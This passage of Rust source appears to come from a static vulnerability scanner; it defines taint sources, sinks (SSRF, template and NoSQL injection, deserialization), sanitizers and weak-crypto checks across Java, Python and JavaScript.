        "axios" | "got" | "request" if ci.recv.is_empty() && (ci.file.contains("'axios'") || ci.file.contains("'got'") || ci.file.contains("'request'") || ci.file.contains("\"axios\"") || ci.file.contains("\"request\"")) => {
            out.push(sm("ssrf", ArgSel::Idx(&[0])))
        }
        "unserialize" => out.push(sm("unsafe-deserialization", ArgSel::Idx(&[0]))),
        "render" | "compile" | "renderString" if ci.recv == "ejs" || ci.recv == "pug" || ci.recv == "Handlebars" || ci.recv == "handlebars" || ci.recv == "nunjucks" => {
            out.push(sm("template-injection", ArgSel::Idx(&[0])))
        }
        "find" | "findOne" | "findOneAndUpdate" | "findOneAndDelete" | "updateOne" | "updateMany" | "deleteOne" | "deleteMany" | "countDocuments" | "where"
            if ci.file.contains("mongo") || ci.file.contains("mongoose") =>
        {
            out.push(SinkMatch { rule: "nosql-injection", args: ArgSel::Idx(&[0]), object_only: true })
        }
        _ => {}
    }
}

/// Where attacker input enters through a call.
pub struct SourceHit {
    pub channel: String,
    pub weak_random: bool,
}

pub fn source_call(ci: &CallInfo, first_arg_lit: Option<&str>) -> Option<SourceHit> {
    let n = ci.name;
    let lit = |what: &str| match first_arg_lit {
        Some(l) => format!("the `{l}` {what}"),
        None => format!("a {what}"),
    };
    match ci.lang {
        Lang::Java => {
            if ci.is_new {
                return match n {
                    "Random" => Some(SourceHit { channel: "java.util.Random".into(), weak_random: true }),
                    _ => None,
                };
            }
            let req = || ci.recv_is(&["HttpServletRequest", "ServletRequest", "HttpServletRequestWrapper"], &["request", "req", "httprequest", "servletrequest"]);
            match n {
                "getParameter" if req() => Some(SourceHit { channel: lit("request parameter"), weak_random: false }),
                "getParameterValues" | "getParameterMap" | "getParameterNames" if req() => Some(SourceHit { channel: "request parameters".into(), weak_random: false }),
                "getHeader" | "getHeaders" if req() => Some(SourceHit { channel: lit("HTTP header"), weak_random: false }),
                "getHeaderNames" if req() => Some(SourceHit { channel: "HTTP header names".into(), weak_random: false }),
                "getCookies" if req() => Some(SourceHit { channel: "a cookie".into(), weak_random: false }),
                "getQueryString" if req() => Some(SourceHit { channel: "the query string".into(), weak_random: false }),
                "getInputStream" | "getReader" | "getPart" | "getParts" if req() => Some(SourceHit { channel: "the request body".into(), weak_random: false }),
                "getPathInfo" | "getRequestURI" | "getRequestURL" | "getServletPath" if req() => Some(SourceHit { channel: "the request path".into(), weak_random: false }),
                "random" if ci.full_is(&["Math.random"]) => Some(SourceHit { channel: "Math.random()".into(), weak_random: true }),
                _ => None,
            }
        }
        Lang::Python => {
            let reqish = ci.recv.starts_with("request.") || ci.recv == "request";
            match n {
                "get" | "getlist" | "get_json" | "get_data" if reqish => Some(SourceHit { channel: lit("request parameter"), weak_random: false }),
                "input" if ci.full == "input" => None,
                // every module-level function of `random` is the Mersenne Twister (not `random.SystemRandom()`)
            _ if ci.recv == "random" && !matches!(n, "seed" | "SystemRandom" | "getstate" | "setstate" | "Random") => {
                    Some(SourceHit { channel: format!("random.{n}()"), weak_random: true })
                }
                _ => None,
            }
        }
        _ => {
            let reqish = ci.recv_is(&[], &["req", "request", "ctx.request"]);
            match n {
                "get" | "header" | "param" if reqish && ci.recv != "request" => Some(SourceHit { channel: lit("request field"), weak_random: false }),
                "random" if ci.full == "Math.random" => Some(SourceHit { channel: "Math.random()".into(), weak_random: true }),
                _ => None,
            }
        }
    }
}

/// Attacker input reached through a property/attribute read (`req.query.id`, `request.args`).
pub fn source_member(lang: Lang, text: &str) -> Option<String> {
    let t: String = text.chars().filter(|c| !c.is_whitespace()).collect();
    // class-based views and request wrappers: self.request.GET, self.request.form
    // module-qualified access to the flask request global: flask.request.args, flask.request.form
    let t = if lang == Lang::Python {
        let t = t.strip_prefix("self.").map(|x| x.to_string()).unwrap_or(t);
        t.strip_prefix("flask.").map(|x| x.to_string()).unwrap_or(t)
    } else {
        t
    };
    match lang {
        Lang::Python => {
            for (p, what) in [
                ("request.args", "query parameters"),
                ("request.form", "form fields"),
                ("request.values", "request values"),
                ("request.json", "the JSON body"),
                ("request.data", "the request body"),
                ("request.cookies", "cookies"),
                ("request.headers", "HTTP headers"),
                ("request.files", "uploaded files"),
                ("request.GET", "query parameters"),
                ("request.POST", "form fields"),
                ("request.body", "the request body"),
                ("request.COOKIES", "cookies"),
                ("request.META", "request headers"),
                ("request.query_params", "query parameters"),
                ("request.path_params", "path parameters"),
                ("request.path", "the request path"),
                ("request.query_string", "the query string"),
                ("request.full_path", "the request path"),
                ("request.url", "the request URL"),
                // aiohttp
                ("request.match_info", "path parameters"),
                ("request.query", "query parameters"),
                ("request.rel_url", "the request URL"),
                ("request.raw_path", "the request path"),
                ("request.path_qs", "the request path"),
            ] {
                if t == p || t.starts_with(&format!("{p}.")) || t.starts_with(&format!("{p}[")) {
                    return Some(what.to_string());
                }
            }
            None
        }
        Lang::Java => None,
        _ => {
            for base in ["req", "request", "ctx.request", "ctx"] {
                for (p, what) in [
                    ("query", "query parameter"),
                    ("body", "body field"),
                    ("params", "path parameter"),
                    ("cookies", "cookie"),
                    ("signedCookies", "cookie"),
                    ("headers", "HTTP header"),
                    ("url", "the request URL"),
                    ("originalUrl", "the request URL"),
                    ("path", "the request path"),
                    ("hostname", "the Host header"),
                ] {
                    let pre = format!("{base}.{p}");
                    if t == pre || t.starts_with(&format!("{pre}.")) || t.starts_with(&format!("{pre}[")) {
                        let field = t[pre.len()..].trim_start_matches('.').trim_start_matches('[').trim_end_matches(']').trim_matches('\'').trim_matches('"');
                        let field = field.split(['.', '[']).next().unwrap_or("");
                        return Some(if field.is_empty() { what.to_string() } else { format!("the `{field}` {what}") });
                    }
                }
            }
            for (p, what) in [
                ("location.hash", "the URL fragment"),
                ("location.search", "the URL query"),
                ("location.href", "the page URL"),
                ("window.location.hash", "the URL fragment"),
                ("window.location.search", "the URL query"),
                ("document.URL", "the page URL"),
                ("document.referrer", "the referrer"),
                ("window.name", "window.name"),
            ] {
                if t == p || t.starts_with(&format!("{p}.")) {
                    return Some(what.to_string());
                }
            }
            None
        }
    }
}

/// Attacker-controlled attributes on a stdlib `http.server` / `socketserver` request handler
/// (`self.path`, `self.headers`, `self.rfile`, the raw request line). These are safe to treat as
/// sources ONLY inside a handler subclass — the caller gates this on the enclosing class's bases,
/// so bare `.path` / `.headers` elsewhere stay untainted and precision holds.
pub fn stdlib_http_handler_member(text: &str) -> Option<&'static str> {
    let t: String = text.chars().filter(|c| !c.is_whitespace()).collect();
    for (p, what) in [
        ("self.path", "the request path"),
        ("self.headers", "HTTP headers"),
        ("self.rfile", "the request body"),
        ("self.requestline", "the request line"),
        ("self.raw_requestline", "the request line"),
    ] {
        if t == p || t.starts_with(&format!("{p}.")) || t.starts_with(&format!("{p}[")) {
            return Some(what);
        }
    }
    None
}

/// Taint classes a call removes from its input. `None` = not a sanitizer.
pub fn sanitizer(ci: &CallInfo) -> Option<u32> {
    use class::*;
    let n = ci.name;
    let f = ci.full;
    let all = INPUT | SECRET_CTX;
    match ci.lang {
        Lang::Java => match n {
            "encodeForHTML" | "encodeForHTMLAttribute" | "encodeForJavaScript" | "encodeForCSS" | "escapeHtml" | "escapeHtml4" | "htmlEscape" | "forHtml"
            | "forHtmlContent" | "forHtmlAttribute" | "escapeXml" => Some(XSS),
            "encodeForSQL" => Some(SQL),
            "encodeForLDAP" | "encodeForDN" | "filterEncode" => Some(LDAP),
            "encodeForXPath" => Some(XPATH),
            "encodeForOS" => Some(CMD),
            "encodeForURL" => Some(XSS | PATH | CMD | SQL | LDAP | XPATH),
            "encode" if f.ends_with("URLEncoder.encode") => Some(XSS | PATH | CMD | SQL | LDAP | XPATH),
            "parseInt" | "parseLong" | "parseDouble" | "parseFloat" | "parseBoolean" | "parseShort" | "parseByte" => Some(all & !SECRET_CTX),
            "valueOf" if ["Integer", "Long", "Double", "Float", "Boolean", "Short"].iter().any(|t| f.ends_with(&format!("{t}.valueOf"))) => Some(all & !SECRET_CTX),
            "fromString" if f.ends_with("UUID.fromString") => Some(all),
            "getName" if f.ends_with("FilenameUtils.getName") => Some(PATH),
            "normalize" if f.ends_with("FilenameUtils.normalize") => None,
            _ => None,
        },
        Lang::Python => match n {
            "int" | "float" | "bool" if f == n => Some(all & !SECRET_CTX),
            "UUID" => Some(all),
            "escape" | "clean" | "linkify" => Some(XSS),
            "quote" if f == "shlex.quote" || f == "pipes.quote" || f == "quote" && ci.file.contains("shlex") => Some(CMD),
            "quote" | "quote_plus" if f.contains("parse") || f.contains("urllib") => Some(XSS | PATH | CMD | SQL),
            "basename" if f.ends_with("path.basename") => Some(PATH),
            "secure_filename" => Some(PATH),
            "escape_filter_chars" | "escape_dn_chars" => Some(LDAP),
            "literal_eval" => Some(CODE),
            // Jinja2 autoescapes template data; jsonify answers application/json
            "render_template" | "jsonify" if f == n || f.starts_with("flask.") => Some(XSS),
            _ => None,
        },
        _ => match n {
            "parseInt" | "parseFloat" | "Number" | "Boolean" | "isNaN" => Some(all & !SECRET_CTX),
            "encodeURIComponent" => Some(XSS | PATH | CMD | REDIRECT | SSRF),
            "escape" | "escapeHtml" | "encode" | "sanitize" | "sanitizeHtml" | "xss" | "filterXSS" | "escapeHTML" | "htmlEscape" => Some(XSS),
            "basename" if ci.recv == "path" => Some(PATH),
            "escapeId" | "format" if ci.recv == "mysql" || ci.recv == "SqlString" || ci.recv == "sqlstring" => Some(SQL),
            "quote" if ci.recv == "shellescape" || ci.recv.contains("shell") => Some(CMD),
            "String" => Some(NOSQL),
            _ => None,
        },
    }
}

/// Calls whose result carries no attacker-controlled characters (lengths, booleans, hashes).
pub fn safe_result(ci: &CallInfo) -> bool {
    let n = ci.name;
    match ci.lang {
        Lang::Java => matches!(
            n,
            "length" | "size" | "isEmpty" | "equals" | "equalsIgnoreCase" | "contains" | "containsKey" | "startsWith" | "endsWith" | "indexOf" | "lastIndexOf"
                | "hashCode" | "compareTo" | "matches" | "hasMoreElements" | "hasNext" | "booleanValue" | "intValue" | "getClass" | "isNull" | "exists"
                | "isDirectory" | "getContentLength" | "getMethod" | "digest" | "getSession" | "getWriter" | "getOutputStream"
        ) || (ci.recv.contains("MessageDigest") && n == "getInstance"),
        Lang::Python => matches!(n, "len" | "isinstance" | "startswith" | "endswith" | "isdigit" | "isalnum" | "isnumeric" | "isdecimal" | "exists" | "isfile" | "isdir" | "count" | "index" | "find" | "hexdigest" | "digest"),
        _ => matches!(n, "includes" | "startsWith" | "endsWith" | "indexOf" | "lastIndexOf" | "test" | "has" | "isArray" | "hasOwnProperty" | "digest" | "localeCompare"),
    }
}

/// Weak crypto / hash checks on a call with a constant algorithm argument.
pub fn crypto_check(ci: &CallInfo, alg: &str) -> Option<&'static str> {
    let a = alg.trim().to_ascii_uppercase();
    let weak_hash = |a: &str| matches!(a, "MD2" | "MD4" | "MD5" | "SHA" | "SHA1" | "SHA-1");
    let weak_cipher = |a: &str| {
        let base = a.split('/').next().unwrap_or("");
        let mode = a.split('/').nth(1).unwrap_or("");
        matches!(base, "DES" | "DESEDE" | "TRIPLEDES" | "3DES" | "RC2" | "RC4" | "ARCFOUR" | "BLOWFISH") || mode == "ECB" || (base == "AES" && !a.contains('/'))
    };
    match ci.lang {
        Lang::Java => match ci.name {
            "getInstance" if ci.full.ends_with("MessageDigest.getInstance") && weak_hash(&a) => Some("weak-hash"),
            "getInstance" if ci.full.ends_with("Cipher.getInstance") && weak_cipher(&a) => Some("weak-crypto"),
            // a key generator names no mode: only the algorithm itself can be weak
            "getInstance" if ci.full.ends_with("KeyGenerator.getInstance") && weak_cipher(&a) && !a.starts_with("AES") => Some("weak-crypto"),
            _ => None,
        },
        Lang::Python => match ci.name {
            "new" if ci.full == "hashlib.new" && weak_hash(&a.replace('_', "-")) => Some("weak-hash"),
            _ => None,
        },
        _ => match ci.name {
            "createHash" if weak_hash(&a) => Some("weak-hash"),
            "createCipheriv" | "createCipher" if a.starts_with("DES") || a.contains("ECB") || a.starts_with("RC4") || a.starts_with("BF") => Some("weak-crypto"),
            _ => None,
        },
    }
}
